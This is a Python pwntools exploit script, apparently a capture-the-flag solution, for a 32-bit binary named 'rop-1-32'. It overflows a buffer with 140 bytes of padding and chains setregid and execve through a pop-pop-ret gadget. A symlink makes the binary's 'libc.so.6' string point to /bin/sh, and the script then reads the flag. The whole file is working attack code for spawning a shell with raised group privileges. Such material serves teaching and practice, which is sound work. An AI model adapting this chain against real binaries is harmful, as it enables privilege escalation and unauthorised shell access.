from pwn import *
import os, re

elf = ELF('./rop-1-32')

# string in the binary used for /bin/sh
bin_sh = next(elf.search(b'libc.so.6'))

# functiona addresses
setregid = elf.symbols['setregid']
execve = elf.symbols['execve']

# symbolic link to make that string point to /bin/sh
if not os.path.exists('./libc.so.6'):
    os.symlink('/bin/sh', './libc.so.6')

io = elf.process(env={"PATH" : ".:" + os.environ["PATH"]})

# pop, pop, ret gadget
pop_pop_ret = 0x080486ca

payload = b"A" * 140

# setregid(50000, 500000)
payload += p32(setregid)
payload += p32(pop_pop_ret)
payload += p32(50000) + p32(50000)

# execve("/bin/sh", 0, 0)
payload += p32(execve)
payload += p32(0x0) # dummy return address
payload += p32(bin_sh)
payload += p32(0) + p32(0)

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
